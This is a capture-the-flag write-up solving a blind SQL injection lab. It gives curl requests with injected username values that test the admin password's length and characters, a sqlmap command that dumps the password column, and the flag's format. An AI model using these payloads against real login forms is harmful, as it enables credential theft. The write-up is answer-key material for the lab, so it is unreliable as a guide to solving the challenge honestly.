# Writeup: Blind SQLi

## Attack vector

The login form (`POST /`) builds its SQL query by concatenating `username` and `password`. SQL
errors are hidden and the page only says `Login successful!` (200) or `Invalid username or
password.` (401): a boolean blind SQL injection. The admin's password is the flag.

## Tools

- `curl`, or a short script (Python `requests`), or `sqlmap`

## Steps

### 1. Confirm the injection

```bash
curl -s -d "username=admin'--&password=x" http://TARGET/        # Login successful!
curl -s -d "username=admin' AND 1=2--&password=x" http://TARGET/ # Invalid ...
```

### 2. Ask yes/no questions about the password

```bash
# Length
curl -s -d "username=admin' AND length(password)>20--&password=x" http://TARGET/
# Character i (binary search on its code point)
curl -s -d "username=admin' AND unicode(substr(password,1,1))>64--&password=x" http://TARGET/
```

Repeat for every position (about 7 requests per character with a binary search), or let a tool do it:

```bash
sqlmap -u http://TARGET/ --data "username=admin&password=x" -p username --technique=B \
       --dbms=sqlite -T users -C password --dump --batch
```

## Flag

The flag is the admin's password. It is generated for each lab instance, so it has the form
`CTF{Bl1nd_SQl_1nj3ct10n_<16 hex chars>}` and differs from the one other players get.
